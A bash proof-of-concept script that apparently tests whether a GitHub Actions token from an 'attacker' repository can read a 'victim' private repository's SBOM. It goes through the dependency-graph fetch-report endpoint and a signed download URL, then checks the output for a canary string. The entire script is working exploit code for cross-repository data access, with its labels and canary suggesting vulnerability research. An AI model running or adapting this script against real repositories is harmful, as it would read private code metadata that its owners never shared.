#!/usr/bin/env bash
set -euo pipefail

api="https://api.github.com"
victim="toofikz2/private-target-canary"
canary="codexsbom-20260807t012851z-7e0153615cac6a2d"
cred_hash="$(printf '%s' "$GH_TOKEN" | sha256sum | cut -c1-12)"

echo "# principal: github-actions[bot] cred=$cred_hash"
echo "# attacker-repository: ${GITHUB_REPOSITORY:-unknown}"

request() {
  local label="$1"
  local url="$2"
  local headers="/tmp/${label}.headers"
  local body="/tmp/${label}.body"

  echo "===== $label ====="
  echo "GET $url"
  curl -sS -D "$headers" -o "$body" \
    -H "Authorization: Bearer $GH_TOKEN" \
    -H "Accept: application/vnd.github+json" \
    -H "X-GitHub-Api-Version: 2026-03-10" \
    "$url"
  cat "$headers"
  cat "$body"
  echo
}

request identity "$api/user"
request victim_repo "$api/repos/$victim"
request direct_sbom "$api/repos/$victim/dependency-graph/sbom"

fetch_headers="/tmp/fetch_report.headers"
fetch_body="/tmp/fetch_report.body"
fetch_url="$api/repos/$victim/dependency-graph/sbom/fetch-report/$SBOM_UUID"
echo "===== fetch_report ====="
echo "GET $fetch_url"
curl -sS -D "$fetch_headers" -o "$fetch_body" \
  -H "Authorization: Bearer $GH_TOKEN" \
  -H "Accept: application/vnd.github+json" \
  -H "X-GitHub-Api-Version: 2026-03-10" \
  "$fetch_url"
cat "$fetch_headers"
cat "$fetch_body"
echo

location="$(awk 'BEGIN{IGNORECASE=1} /^location:/{sub(/^[^:]+:[[:space:]]*/, ""); sub(/\r$/, ""); print; exit}' "$fetch_headers")"
if [[ -n "$location" ]]; then
  echo "===== signed_download_targeted_read ====="
  curl -sS -D /tmp/download.headers -o /tmp/download.body "$location"
  cat /tmp/download.headers
  cat /tmp/download.body
  echo
fi

if grep -Fq "$canary" /tmp/fetch_report.body /tmp/download.body 2>/dev/null; then
  echo "DATA_PRIMITIVE_PASS canary=$canary"
else
  echo "DATA_PRIMITIVE_KILL canary_absent=$canary"
fi

